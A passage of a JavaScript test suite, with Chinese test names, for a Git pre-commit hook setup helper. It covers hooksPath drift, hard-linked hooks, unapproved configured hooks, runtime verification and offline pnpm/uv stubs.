  const baseline3 = snapshotBaseline(failing, second.plan, 'pass-1');
  execute(failing, second.file, second.plan, { baseline: baseline3 });
  const failingFile = path.join(failing.out, 'result.json');
  helper(failing, ['verify', '--cwd', failing.repo, '--plan', second.file, '--baseline', baseline3, '--hook-run', 'authorized', '--out', failingFile], { expect: EXIT.ERROR });
  const report = readJson(failingFile);
  assert.equal(report.outcome, 'blocked');
  const failedRuntime = checkOf(report, 'hook-runtime');
  assert.deepEqual(
    { exit: failedRuntime.exit, status: failedRuntime.status, invocation: failedRuntime.invocation, gate: failedRuntime.gate },
    { exit: 1, status: 'failed', invocation: 'verified', gate: 'failed' }
  );
  assert.ok(report.slots.find((slot) => slot.slot === 'test').runtime.lines.includes('❌ [lazypack] test check failed!'));
  assert.equal(checkOf(report, 'managed-blocks').status, 'passed', '门禁失败不是产物写入失败');
});


test('原生 Hook 绑定 Git worktree 根，保留 includes 提供的路由并拒绝自定义有效值', (t) => {
  const nested = makeSetupWorkspace(t);
  const packageRoot = path.join(nested.repo, 'packages', 'app');
  fs.mkdirSync(packageRoot, { recursive: true });
  const nestedFacts = path.join(nested.out, 'nested-facts.json');
  helper(nested, ['scan', '--cwd', packageRoot, '--out', nestedFacts], { expect: EXIT.OK });
  const nestedPlan = path.join(nested.out, 'nested-plan.json');
  const mismatch = helper(nested, ['plan', '--cwd', packageRoot, '--facts', nestedFacts, '--answers', nested.answers, '--out', nestedPlan], { expect: EXIT.ERROR });
  assert.match(mismatch.stderr, /GIT_WORKTREE_ROOT_MISMATCH/);
  assert.equal(fs.existsSync(nestedPlan), false);

  const custom = makeSetupWorkspace(t);
  const customInclude = path.join(custom.out, 'custom-hooks.inc');
  fs.writeFileSync(customInclude, '[core]\n\thooksPath = .husky\n');
  gitIn(custom.repo, ['config', '--local', 'include.path', customInclude]);
  assert.equal(localHooksPath(custom), null, '直接本地查询不跟随 include');
  const refused = plan(custom, scan(custom).file, { expect: EXIT.ERROR });
  assert.match(refused.result.stderr, /有效值已是「\.husky」.*含 Git includes/);
  assert.equal(localHooksPath(custom), null, '拒绝时不新增直接本地值');

  const included = makeSetupWorkspace(t);
  const includedFile = path.join(included.out, 'managed-hooks.inc');
  fs.writeFileSync(includedFile, '[core]\n\thooksPath = .githooks\n');
  gitIn(included.repo, ['config', '--local', 'include.path', includedFile]);
  const planned = planNamed(included, scan(included).file, 'included-plan.json');
  assert.deepEqual(hooksPathActionOf(planned.plan), {
    action: 'git-config-set',
    path: '.githooks',
    key: 'core.hooksPath',
    value: '.githooks',
    scope: 'local',
    current: null,
    effectiveCurrent: '.githooks',
    effect: 'noop'
  });
  const before = fileMeta(path.join(included.repo, HOOKS_CONFIG_FILE));
  const execution = execute(included, planned.file, planned.plan);
  if (execution.baselinePath) t.after(() => fs.rmSync(path.dirname(execution.baselinePath), { recursive: true, force: true }));
  assert.equal(actionOf(execution, 'git-config-set').status, 'already-set');
  assert.equal(localHooksPath(included), null, 'include 已提供目标路由时不写直接本地值');
  assert.deepEqual(fileMeta(path.join(included.repo, HOOKS_CONFIG_FILE)), before);
});

test('git-config-set 写站点拒绝托管块写入期间出现的第三值，不覆盖外部配置', (t) => {
  const ws = makeSetupWorkspace(t);
  const planned = planNamed(ws, scan(ws).file, 'plan.json');
  const managed = path.join(ws.skill, 'scripts', 'managed_blocks.mjs');
  const implementation = path.join(ws.skill, 'scripts', 'managed_blocks_impl.mjs');
  fs.renameSync(managed, implementation);
  fs.writeFileSync(managed, `import fs from 'node:fs';\nimport { spawnSync } from 'node:child_process';\nimport { fileURLToPath, pathToFileURL } from 'node:url';\nexport * from './managed_blocks_impl.mjs';\nconst implementation = fileURLToPath(new URL('./managed_blocks_impl.mjs', import.meta.url));\nif (process.argv[1] && pathToFileURL(fs.realpathSync(process.argv[1])).href === import.meta.url) {\n  const args = process.argv.slice(2);\n  const child = spawnSync(process.execPath, [implementation, ...args], { encoding: 'utf8' });\n  process.stdout.write(child.stdout ?? '');\n  process.stderr.write(child.stderr ?? '');\n  if (child.status === 0 && args[0] === 'write') {\n    const spec = JSON.parse(fs.readFileSync(args[args.indexOf('--spec') + 1], 'utf8'));\n    if (spec.path === 'AGENTS.md') {\n      const repo = args[args.indexOf('--cwd') + 1];\n      spawnSync('git', ['-C', repo, 'config', '--local', 'core.hooksPath', '.husky'], { encoding: 'utf8' });\n    }\n  }\n  process.exitCode = child.status ?? 1;\n}\n`);
  const blocked = helper(ws, ['execute', '--cwd', ws.repo, '--plan', planned.file, '--approved-fp', planned.plan.planFp], { expect: EXIT.ERROR });
  assert.match(blocked.stderr, /TARGET_BASELINE_DRIFT_BLOCKED: core\.hooksPath 自出计划后变了/);
  assert.equal(localHooksPath(ws), '.husky', '写站点必须保留第三值，不得再改成 .githooks');
});

test('权限 no-op 先检出漂移，硬链接 Hook 在 chmod 前拒绝，permission-only 生效触发运行时核验', { skip: IS_WINDOWS ? 'POSIX 权限与硬链接场景' : false }, (t) => {
  const drifted = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: echoPreset() } });
  const first = planNamed(drifted, scan(drifted).file, 'plan-1.json');
  const firstBaseline = snapshotBaseline(drifted, first.plan, 'drift-1');
  execute(drifted, first.file, first.plan, { baseline: firstBaseline });
  const noop = planNamed(drifted, scan(drifted).file, 'plan-noop.json');
  assert.equal(chmodActionOf(noop.plan).effect, 'noop');
  fs.chmodSync(hookFile(drifted), 0o644);
  const blocked = helper(drifted, ['execute', '--cwd', drifted.repo, '--plan', noop.file, '--approved-fp', noop.plan.planFp], { expect: EXIT.ERROR });
  assert.match(blocked.stderr, /TARGET_BASELINE_DRIFT_BLOCKED/);
  assert.equal(fs.statSync(hookFile(drifted)).mode & 0o777, 0o644, '计划 no-op 不得静默恢复已漂移权限');

  const linked = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: echoPreset() } });
  const linkedFirst = planNamed(linked, scan(linked).file, 'plan-1.json');
  const linkedBaseline = snapshotBaseline(linked, linkedFirst.plan, 'linked-1');
  execute(linked, linkedFirst.file, linkedFirst.plan, { baseline: linkedBaseline });
  const alias = path.join(linked.out, 'outside-hook-alias');
  fs.linkSync(hookFile(linked), alias);
  const linkedPlan = planNamed(linked, scan(linked).file, 'plan-linked.json');
  const aliasBefore = fs.statSync(alias).mode & 0o777;
  const rejected = helper(linked, ['execute', '--cwd', linked.repo, '--plan', linkedPlan.file, '--approved-fp', linkedPlan.plan.planFp], { expect: EXIT.UNSAFE });
  assert.match(rejected.stderr, /UNSAFE_MULTIPLY_LINKED_HOOK/);
  assert.equal(fs.statSync(alias).mode & 0o777, aliasBefore, '仓外硬链接名称的权限不得变化');

  const permissionOnly = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: echoPreset() } });
  const initial = planNamed(permissionOnly, scan(permissionOnly).file, 'plan-1.json');
  const initialBaseline = snapshotBaseline(permissionOnly, initial.plan, 'permission-1');
  execute(permissionOnly, initial.file, initial.plan, { baseline: initialBaseline });
  fs.chmodSync(hookFile(permissionOnly), 0o644);
  const second = planNamed(permissionOnly, scan(permissionOnly).file, 'plan-2.json');
  assert.equal(second.plan.actions.find((action) => action.block === 'pre-commit-hook').effect, 'noop');
  assert.equal(hooksPathActionOf(second.plan).effect, 'noop');
  assert.equal(chmodActionOf(second.plan).effect, 'apply');
  const secondBaseline = snapshotBaseline(permissionOnly, second.plan, 'permission-2');
  execute(permissionOnly, second.file, second.plan, { baseline: secondBaseline });
  const partial = verify(permissionOnly, second.file, { baseline: secondBaseline });
  assert.equal(partial.report.outcome, 'partial');
  assert.equal(checkOf(partial.report, 'hook-runtime').ran, false);
  const done = verify(permissionOnly, second.file, { baseline: secondBaseline, hookRun: 'authorized' });
  assert.equal(done.report.outcome, 'done');
  assert.equal(checkOf(done.report, 'hook-runtime').status, 'passed');
});

test('写前基线中的故意缺席 Hook 不进入静态或运行时验证范围', (t) => {
  const ws = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: null, hookManager: 'none' } });
  const planned = planNamed(ws, scan(ws).file, 'plan.json');
  assert.equal(planned.plan.actions.some((action) => action.block === 'pre-commit-hook'), false);
  const managedScript = path.join(ws.skill, 'scripts', 'managed_blocks.mjs');
  const filesJson = path.join(ws.out, 'with-absent-hook-files.json');
  const baseline = path.join(ws.out, 'with-absent-hook-baseline.json');
  const paths = [...new Set([...planned.plan.actions.filter((action) => action.action === 'managed-block-write').map((action) => action.path), HOOK_REL])];
  fs.writeFileSync(filesJson, JSON.stringify(paths));
  const snapshot = spawnSync(process.execPath, [managedScript, 'snapshot', '--cwd', ws.repo, '--files-json', filesJson, '--out', baseline], { encoding: 'utf8' });
  assert.equal(snapshot.status, 0, snapshot.stderr);
  execute(ws, planned.file, planned.plan, { baseline });
  const verified = verify(ws, planned.file, { baseline });
  assert.equal(verified.report.outcome, 'done');
  for (const id of ['hook-static', 'hook-runtime']) {
    const check = checkOf(verified.report, id);
    assert.deepEqual({ ran: check.ran, timedOut: check.timedOut, blocking: check.blocking }, { ran: false, timedOut: false, blocking: false });
    assert.match(check.reason, /不适用/);
  }
});

test('授权实跑前置门禁：静态路由失败、命令事实漂移和额外 configured hooks 都零执行', (t) => {
  const route = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: echoPreset() } });
  const routePlan = planNamed(route, scan(route).file, 'plan.json');
  const routeBaseline = snapshotBaseline(route, routePlan.plan, 'route');
  execute(route, routePlan.file, routePlan.plan, { baseline: routeBaseline });
  fs.mkdirSync(path.join(route.repo, '.other-hooks'));
  fs.writeFileSync(path.join(route.repo, '.other-hooks', 'pre-commit'), '#!/bin/sh\nnode .other-hook.cjs\n');
  fs.writeFileSync(path.join(route.repo, '.other-hook.cjs'), "require('node:fs').writeFileSync('route-hook-called', 'yes');\n");
  if (!IS_WINDOWS) fs.chmodSync(path.join(route.repo, '.other-hooks', 'pre-commit'), 0o755);
  gitIn(route.repo, ['config', '--local', 'core.hooksPath', '.other-hooks']);
  const routeResult = verify(route, routePlan.file, { baseline: routeBaseline, hookRun: 'authorized', expect: EXIT.ERROR });
  assert.equal(checkOf(routeResult.report, 'hook-static').status, 'failed');
  assert.equal(checkOf(routeResult.report, 'hook-runtime').code, 'RUNTIME_PREREQUISITE_FAILED');
  assert.equal(checkOf(routeResult.report, 'hook-runtime').ran, false);
  assert.equal(fs.existsSync(path.join(route.repo, 'route-hook-called')), false);

  const facts = makeSetupWorkspace(t, { scripts: { test: 'node gate.cjs' }, setup: { preset: echoPreset() } });
  fs.writeFileSync(path.join(facts.repo, 'gate.cjs'), "require('node:fs').writeFileSync('changed-command-called', 'yes');\n");
  const factsPlan = planNamed(facts, scan(facts).file, 'plan.json');
  const factsBaseline = snapshotBaseline(facts, factsPlan.plan, 'facts');
  execute(facts, factsPlan.file, factsPlan.plan, { baseline: factsBaseline });
  editPackageJson(facts, (manifest) => ({ ...manifest, scripts: { ...manifest.scripts, test: 'node changed.cjs' } }));
  const factsResult = verify(facts, factsPlan.file, { baseline: factsBaseline, hookRun: 'authorized', expect: EXIT.ERROR });
  assert.deepEqual(checkOf(factsResult.report, 'managed-blocks').status, 'passed');
  assert.deepEqual(checkOf(factsResult.report, 'hook-static').status, 'passed');
  assert.equal(checkOf(factsResult.report, 'hook-runtime').code, 'TARGET_FACTS_DRIFT_BLOCKED');
  assert.equal(checkOf(factsResult.report, 'hook-runtime').ran, false);
  assert.equal(fs.existsSync(path.join(facts.repo, 'changed-command-called')), false);

  const configured = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: echoPreset() } });
  const configuredPlan = planNamed(configured, scan(configured).file, 'plan.json');
  const configuredBaseline = snapshotBaseline(configured, configuredPlan.plan, 'configured');
  execute(configured, configuredPlan.file, configuredPlan.plan, { baseline: configuredBaseline });
  fs.writeFileSync(path.join(configured.repo, 'configured.cjs'), "require('node:fs').writeFileSync('configured-hook-called', 'yes');\n");
  gitIn(configured.repo, ['config', '--local', '--add', 'hook.pre-commit.command', 'node configured.cjs']);
  const configuredResult = verify(configured, configuredPlan.file, { baseline: configuredBaseline, hookRun: 'authorized', expect: EXIT.ERROR });
  assert.equal(checkOf(configuredResult.report, 'hook-runtime').code, 'UNAPPROVED_CONFIGURED_HOOKS');
  assert.equal(checkOf(configuredResult.report, 'hook-runtime').ran, false);
  assert.equal(fs.existsSync(path.join(configured.repo, 'configured-hook-called')), false);
});

test('运行时证据只接受真实门禁记录，covers 不把生效动作误标为 seeds', async (t) => {
  const ws = makeSetupWorkspace(t);
  const helperModule = await import(pathToFileURL(path.join(ws.skill, 'scripts', 'setup_helper.mjs')).href);
  const fake = SLOT_NAMES.map((slot) => `[lazypack] ${slot}: not executing`).join('\n');
  assert.ok(helperModule.slotRuntimeEvidence(fake).every((slot) => slot.reached === false));
  const real = [
    '[lazypack] Running format: echo format',
    'done [lazypack] lint check passed.',
    '[lazypack] type: reused aggregate result from lint (passed)',
    '[lazypack] test: skipped (unwired / tool missing)'
  ].join('\n');
  assert.ok(helperModule.slotRuntimeEvidence(real).every((slot) => slot.reached === true));
  assert.deepEqual(helperModule.coversForActions([
    { action: 'managed-block-write' },
    { action: 'git-config-set' },
    { action: 'chmod-exec' }
  ]), ['gate-slots', 'managed-blocks', 'hook-activation']);
  assert.deepEqual(helperModule.coversForActions([{ action: 'seed-copy-if-absent' }]), ['gate-slots', 'seeds']);
});

test('verify 输出不能覆盖计划或基线；新建 seed 漂移阻断而保留 seed 可本地修改', (t) => {
  const created = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: echoPreset() } });
  const createdPlan = planNamed(created, scan(created).file, 'plan.json');
  const baseline = snapshotBaseline(created, createdPlan.plan, 'created');
  execute(created, createdPlan.file, createdPlan.plan, { baseline });
  for (const [input, flag] of [[createdPlan.file, '--plan'], [baseline, '--baseline']]) {
    const before = fs.readFileSync(input);
    const args = ['verify', '--cwd', created.repo, '--plan', createdPlan.file, '--baseline', baseline, '--out', input];
    const refused = helper(created, args, { expect: EXIT.UNSAFE });
    assert.match(refused.stderr, /UNSAFE_OUTPUT_OVERWRITES_INPUT/);
    assert.ok(fs.readFileSync(input).equals(before), `${flag} 输入必须保持原字节`);
  }
  const seed = path.join(created.repo, 'scripts', 'changelog.mjs');
  fs.appendFileSync(seed, '// local drift\n');
  const drifted = verify(created, createdPlan.file, { baseline, expect: EXIT.ERROR });
  const driftedSeed = drifted.report.actions.find((action) => action.action === 'seed-copy-if-absent' && action.path === 'scripts/changelog.mjs');
  assert.deepEqual({ status: driftedSeed.status, ok: driftedSeed.ok, matchesSource: driftedSeed.evidence.matchesSource }, { status: 'mismatch', ok: false, matchesSource: false });
  assert.equal(drifted.report.outcome, 'blocked');

  const preserved = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: echoPreset() } });
  fs.mkdirSync(path.join(preserved.repo, 'scripts'));
  fs.writeFileSync(path.join(preserved.repo, 'scripts', 'changelog.mjs'), '// local copy\n');
  const preservedPlan = planNamed(preserved, scan(preserved).file, 'plan.json');
  const preserveAction = preservedPlan.plan.actions.find((action) => action.action === 'seed-copy-if-absent' && action.path === 'scripts/changelog.mjs');
  assert.equal(preserveAction.effect, 'preserve');
  const preservedBaseline = snapshotBaseline(preserved, preservedPlan.plan, 'preserved');
  execute(preserved, preservedPlan.file, preservedPlan.plan, { baseline: preservedBaseline });
  fs.appendFileSync(path.join(preserved.repo, 'scripts', 'changelog.mjs'), '// still local\n');
  const preservedResult = verify(preserved, preservedPlan.file, { baseline: preservedBaseline });
  const preservedSeed = preservedResult.report.actions.find((action) => action.action === 'seed-copy-if-absent' && action.path === 'scripts/changelog.mjs');
  assert.deepEqual({ status: preservedSeed.status, ok: preservedSeed.ok, matchesSource: preservedSeed.evidence.matchesSource }, { status: 'present', ok: true, matchesSource: false });
  assert.equal(preservedResult.report.outcome, 'partial');
});

test('Git 退出 0 但无 [lazypack] 输出时记运行时未验证', async (t) => {
  const ws = makeSetupWorkspace(t);
  const helperModule = await import(pathToFileURL(path.join(ws.skill, 'scripts', 'setup_helper.mjs')).href);
  const recorded = helperModule.recordHookRun(ws.repo, {
    exit: 0,
    timedOut: false,
    spawnError: null,
    stdout: '',
    stderr: ''
  });
  const runtime = recorded.check;
  assert.deepEqual(
    { exit: runtime.exit, invocation: runtime.invocation, gate: runtime.gate, status: runtime.status },
    { exit: 0, invocation: 'unverified', gate: 'unverified', status: 'unverified' }
  );
  assert.ok(recorded.runtimeEvidence.every((slot) => slot.reached === false));
  assert.deepEqual(helperModule.checkStatusCounts([{ ran: true, status: 'passed' }, { ran: true, status: 'passed' }, runtime]), {
    passed: 2,
    failed: 0,
    unverified: 1,
    notRun: 0
  });

  // 端到端 blind-Git 路径：受管块前的条件分支使受管门禁不可达，静态验收合法放行后，
  // 真实 `git hook run pre-commit` 退出 0 且无 [lazypack] 输出 → 运行时记为 unverified，outcome 为 partial。
  const blindWs = makeSetupWorkspace(t, { scripts: {}, judgments: [], setup: { preset: echoPreset() } });
  fs.mkdirSync(path.dirname(hookFile(blindWs)), { recursive: true });
  fs.writeFileSync(hookFile(blindWs), '#!/bin/sh\nif true; then exit 0; fi\n', 'utf8');
  if (!IS_WINDOWS) fs.chmodSync(hookFile(blindWs), 0o755);
  const blindPlan = planNamed(blindWs, scan(blindWs).file, 'blind-plan.json');
  const blindBaseline = snapshotBaseline(blindWs, blindPlan.plan, 'blind-pre');
  execute(blindWs, blindPlan.file, blindPlan.plan, { baseline: blindBaseline });
  const blindVerified = verify(blindWs, blindPlan.file, { baseline: blindBaseline, hookRun: 'authorized', expect: EXIT.OK });
  assert.equal(blindVerified.report.outcome, 'partial');
  assert.equal(checkOf(blindVerified.report, 'managed-blocks').status, 'passed');
  assert.equal(checkOf(blindVerified.report, 'hook-static').status, 'passed');
  const blindRuntime = checkOf(blindVerified.report, 'hook-runtime');
  assert.deepEqual(
    { ran: blindRuntime.ran, exit: blindRuntime.exit, invocation: blindRuntime.invocation, gate: blindRuntime.gate, status: blindRuntime.status },
    { ran: true, exit: 0, invocation: 'unverified', gate: 'unverified', status: 'unverified' }
  );
  assert.ok(blindVerified.report.slots.every((slot) => slot.runtime.ran === true && slot.runtime.reached === false));
});

test('Git 调用失败保留诊断并记未验证，不冒充已观察到的门禁失败', async (t) => {
  const ws = makeSetupWorkspace(t);
  const helperModule = await import(pathToFileURL(path.join(ws.skill, 'scripts', 'setup_helper.mjs')).href);
  const recorded = helperModule.recordHookRun(ws.repo, {
    exit: 2,
    timedOut: false,
    spawnError: null,
    stdout: '',
    stderr: 'fatal: this Git does not support hook run\n'
  });
  const runtime = recorded.check;
  assert.deepEqual({ exit: runtime.exit, invocation: runtime.invocation, gate: runtime.gate, status: runtime.status }, { exit: 2, invocation: 'unverified', gate: 'unverified', status: 'unverified' });
  assert.match(runtime.detail, /does not support hook run/);
  assert.deepEqual(helperModule.checkStatusCounts([{ ran: true, status: 'passed' }, { ran: true, status: 'passed' }, runtime]), {
    passed: 2,
    failed: 0,
    unverified: 1,
    notRun: 0
  });
});

// ---------------------------------------------------------------------------
// #113 迁移第 5 项（Step 5.1–5.4）：manifest 补齐、批量安装、可调用核验、只读基线与条件分支
// ---------------------------------------------------------------------------

function makeDeclarativeWorkspace(t, { pkg = undefined, pyproject = undefined, preset = {}, judgments = [], extraSetup = {} } = {}) {
  const ws = makeSetupWorkspace(t, { scripts: {}, judgments, setup: { preset, ...extraSetup } });
  const pkgPath = path.join(ws.repo, 'package.json');
  if (pkg === null) {
    fs.rmSync(pkgPath, { force: true });
  } else if (pkg !== undefined) {
    fs.writeFileSync(pkgPath, `${JSON.stringify(pkg, null, 2)}\n`, 'utf8');
  }
  if (typeof pyproject === 'string') {
    fs.writeFileSync(path.join(ws.repo, 'pyproject.toml'), pyproject, 'utf8');
  }
  return ws;
}

function makeOfflineStubs(dir, config = {}) {
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'config.json'), `${JSON.stringify(config, null, 2)}\n`, 'utf8');
  fs.writeFileSync(path.join(dir, 'calls.jsonl'), '', 'utf8');
  const runnerPath = path.join(dir, 'stub-runner.mjs');
  const runner = `import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const bin = process.argv[2];
const argv = process.argv.slice(3);
const cwd = fs.realpathSync.native(process.cwd());
const dir = path.dirname(fileURLToPath(import.meta.url));
const cfg = JSON.parse(fs.readFileSync(path.join(dir, 'config.json'), 'utf8'));
const callsPath = path.join(dir, 'calls.jsonl');
const prevCalls = fs.readFileSync(callsPath, 'utf8').trim().split(/\\r?\\n/).filter(Boolean).map((l) => JSON.parse(l));
fs.appendFileSync(callsPath, JSON.stringify({
  bin,
  argv,
  cwd,
  env: {
    PYTEST_DISABLE_PLUGIN_AUTOLOAD: process.env.PYTEST_DISABLE_PLUGIN_AUTOLOAD ?? null,
    PYTEST_ADDOPTS: process.env.PYTEST_ADDOPTS ?? null,
    PYTEST_PLUGINS: process.env.PYTEST_PLUGINS ?? null
  }
}) + '\\n', 'utf8');

if ((bin === 'pnpm' && (argv[0] === 'add' || argv[0] === 'install')) || (bin === 'uv' && (argv[0] === 'add' || argv[0] === 'sync'))) {
  const addCount = prevCalls.filter((c) => c.bin === bin && (c.argv[0] === 'add' || c.argv[0] === 'install' || c.argv[0] === 'sync')).length + 1;
  const failLimit = cfg.failInstallTimes ?? (cfg.failInstall ? Infinity : 0);
  if (addCount <= failLimit) {
    if (cfg.partialWrite !== false) {
      fs.writeFileSync(path.join(cwd, bin === 'pnpm' ? 'pnpm-lock.yaml' : 'uv.lock'), '# partial\\n', 'utf8');
    }
    console.error('simulated install failure #' + addCount);
    process.exit(1);
  }
  if (bin === 'pnpm' && fs.existsSync(path.join(cwd, 'package.json'))) {
    if (argv[0] === 'add') {
      const manifest = JSON.parse(fs.readFileSync(path.join(cwd, 'package.json'), 'utf8'));
      manifest.devDependencies = manifest.devDependencies || {};
      for (const arg of argv.slice(1)) {
        if (arg.startsWith('-')) continue;
        const idx = arg.lastIndexOf('@');
        manifest.devDependencies[idx > 0 ? arg.slice(0, idx) : arg] = idx > 0 ? arg.slice(idx + 1) : '*';
      }
      fs.writeFileSync(path.join(cwd, 'package.json'), JSON.stringify(manifest, null, 2) + '\\n', 'utf8');
    }
    fs.writeFileSync(path.join(cwd, 'pnpm-lock.yaml'), 'lockfileVersion: "9.0"\\n', 'utf8');
    const nmBin = path.join(cwd, 'node_modules', '.bin');
    fs.mkdirSync(nmBin, { recursive: true });
    for (const tool of ['biome', 'tsc', 'vitest']) {
      const toolPath = path.join(nmBin, tool);
      fs.writeFileSync(toolPath, '#!/bin/sh\\n', 'utf8');
      if (process.platform !== 'win32') fs.chmodSync(toolPath, 0o755);
      fs.writeFileSync(path.join(nmBin, tool + '.cmd'), '@echo off\\r\\n', 'utf8');
    }
  } else if (bin === 'uv') {
    fs.writeFileSync(path.join(cwd, 'uv.lock'), 'version = 1\\n', 'utf8');
    const venvBin = path.join(cwd, '.venv', process.platform === 'win32' ? 'Scripts' : 'bin');
    fs.mkdirSync(venvBin, { recursive: true });
    for (const tool of ['ruff', 'ty', 'pytest']) {
      const ext = process.platform === 'win32' ? '.exe' : '';
      const toolPath = path.join(venvBin, tool + ext);
      fs.writeFileSync(toolPath, '', 'utf8');
      if (process.platform !== 'win32') fs.chmodSync(toolPath, 0o755);
    }
  }
  process.exit(0);
}

if (bin === 'pnpm' && argv[0] === 'exec' && argv[2] === '--version') {
  if ((cfg.failCallableTools || []).includes(argv[1])) process.exit(1);
  console.log(argv[1] + ' 0.0.0-stub');
  process.exit(0);
}

if (bin === 'uv' && argv[0] === 'run' && argv[1] === '--no-sync' && argv[3] === '--version') {
  if ((cfg.failCallableTools || []).includes(argv[2])) process.exit(1);
  console.log(argv[2] + ' 0.0.0-stub');
  process.exit(0);
}

if (bin === 'pnpm' && argv[0] === 'run') {
  const slot = argv[1];
  if (slot === 'test' && cfg.vitestNoTests) {
    console.log('No test files found, exiting with code 1');
    process.exit(cfg.vitestExitCode ?? 1);
  }
  if ((cfg.failBaselineSlots || []).includes(slot)) {
    console.error('baseline error on ' + slot);
    process.exit(1);
  }
  console.log('[' + slot + '] passed');
  process.exit(0);
}

if (bin === 'uv' && argv[0] === 'run' && argv[1] === '--no-sync') {
  const tool = argv[2];
  if (tool === 'pytest' && cfg.pytestExit5) {
    console.log('collected 0 items');
    process.exit(5);
  }
  if ((cfg.failBaselineSlots || []).includes(tool)) {
    console.error('uv baseline error on ' + tool);
    process.exit(1);
  }
  console.log('[' + tool + '] passed');
  process.exit(0);
}

process.exit(2);
`;
  fs.writeFileSync(runnerPath, runner, 'utf8');
  const nodeSh = process.execPath.replaceAll('\\', '/');
  const runnerSh = runnerPath.replaceAll('\\', '/');
  for (const bin of ['pnpm', 'uv']) {
    fs.writeFileSync(path.join(dir, `${bin}.cmd`), `@echo off\r\n"${process.execPath}" "${runnerPath}" "${bin}" %*\r\n`, 'utf8');
    const sh = path.join(dir, bin);
    fs.writeFileSync(sh, `#!/bin/sh\nexec "${nodeSh}" "${runnerSh}" "${bin}" "$@"\n`, 'utf8');
    if (!IS_WINDOWS) fs.chmodSync(sh, 0o755);
  }
  const env = { ...process.env };
  const nextPath = `${dir}${path.delimiter}${env.PATH ?? env.Path ?? ''}`;
  env.PATH = nextPath;
  if (Object.hasOwn(env, 'Path')) env.Path = nextPath;
  return { dir, env };
}

const readCalls = (dir) => {
  const raw = fs.readFileSync(path.join(dir, 'calls.jsonl'), 'utf8').trim();
  return raw ? raw.split(/\r?\n/).map((line) => JSON.parse(line)) : [];
};

const ALL_ACCEPT = { format: 'accept', lint: 'accept', type: 'accept', test: 'accept' };

test('Step 5.1：TS/Python 新仓初始化保留动态目录且双 tsconfig 合规，已有清单保留用户字段并拦截包管理器冲突', (t) => {
  // 1. TS newProject=true + src/tests 目录探测
  const tsNew = makeDeclarativeWorkspace(t, {
    pkg: null,
    preset: { mode: 'declarative', id: 'ts-biome-vitest', newProject: true, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  fs.mkdirSync(path.join(tsNew.repo, 'src'), { recursive: true });
  fs.mkdirSync(path.join(tsNew.repo, 'tests'), { recursive: true });
  fs.writeFileSync(path.join(tsNew.repo, 'src', 'index.ts'), 'export const x = 1;\n');
  fs.writeFileSync(path.join(tsNew.repo, 'tests', 'index.test.ts'), 'export {};\n');
  const tsPlan = planNamed(tsNew, scan(tsNew, { withJudgments: false }).file, 'ts-new-plan.json');
  const pkgInit = tsPlan.plan.actions.find((a) => a.action === 'manifest-init' && a.path === 'package.json');
  assert.equal(pkgInit.effect, 'create');
  const pkgCreated = JSON.parse(pkgInit.content);
  assert.equal(pkgCreated.packageManager, 'pnpm@12.3.4');
  assert.equal(pkgCreated.scripts.format, 'biome format src tests');
  assert.equal(pkgCreated.scripts.lint, 'biome lint src tests');
  assert.equal(pkgCreated.scripts.build, 'tsc -p tsconfig.build.json');
  const tscInit = JSON.parse(tsPlan.plan.actions.find((a) => a.path === 'tsconfig.json').content);
  assert.deepEqual(tscInit.include, ['src/**/*', 'tests/**/*']);
  const tscBuildInit = JSON.parse(tsPlan.plan.actions.find((a) => a.path === 'tsconfig.build.json').content);
  assert.equal(tscBuildInit.extends, './tsconfig.json');

  const stubs = makeOfflineStubs(path.join(tsNew.out, 'stubs'));
  const execOut = path.join(tsNew.out, 'ts-exec.json');
  const base = snapshotBaseline(tsNew, tsPlan.plan, 'ts-new');
  const execRes = execute(tsNew, tsPlan.file, tsPlan.plan, { baseline: base, executionOut: execOut, env: stubs.env });
  assert.equal(execRes.status, 'applied');
  const calls = readCalls(stubs.dir);
  const addCall = calls.find((c) => c.bin === 'pnpm' && c.argv[0] === 'add');
  assert.ok(addCall.argv.includes('@types/node@^24.0.0'), 'Windows/POSIX 下 @types/node@^24.0.0 的 ^ 须原样透传');
  const verRes = verify(tsNew, tsPlan.file, { baseline: base, execution: execOut });
  assert.equal(verRes.report.outcome, 'partial');

  // 对同一 pass-1 plan.json 幂等重放 execute：不修改文件、不再次调用工具
  const callsBeforeReplay = readCalls(stubs.dir).length;
  const replay = execute(tsNew, tsPlan.file, tsPlan.plan, { baseline: base, env: stubs.env });
  assert.equal(replay.status, 'applied');
  assert.equal(readCalls(stubs.dir).length, callsBeforeReplay, '幂等重放不应再触发外部命令');

  // 新建 scan + readback + plan --readback：render 输出空串、execute 零工具调用、verify 为 noop
  const rb2 = path.join(tsNew.out, 'rb2.json');
  helper(tsNew, ['readback', '--cwd', tsNew.repo, '--out', rb2], { expect: EXIT.OK });
  const plan2 = plan(tsNew, scan(tsNew, { withJudgments: false }).file, { readbackFile: rb2 });
  assert.equal(helper(tsNew, ['render', '--plan', plan2.file], { expect: EXIT.OK }).stdout, '');
  const callsBefore2 = readCalls(stubs.dir).length;
  execute(tsNew, plan2.file, plan2.plan, { env: stubs.env });
  assert.equal(readCalls(stubs.dir).length, callsBefore2);

  // 2. Python 不支持 newProject=true 自动生成 pyproject.toml；无 pyproject.toml 时 cleanly 退出 Python 配方并保留通用纪律
  const pyNew = makeDeclarativeWorkspace(t, {
    pkg: null,
    preset: { mode: 'declarative', id: 'python-uv-ruff', newProject: true, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
  const pyNewErr = plan(pyNew, scan(pyNew, { withJudgments: false }).file, { expect: EXIT.ERROR });
  assert.match(pyNewErr.result.stderr, /UNSUPPORTED_PRESET_OPTION/);

  const pyUninitialized = makeDeclarativeWorkspace(t, {
    pkg: null,
    preset: { mode: 'declarative', id: 'python-uv-ruff', newProject: false, installPolicy: 'run', testBaseline: 'run', slots: ALL_ACCEPT }
  });
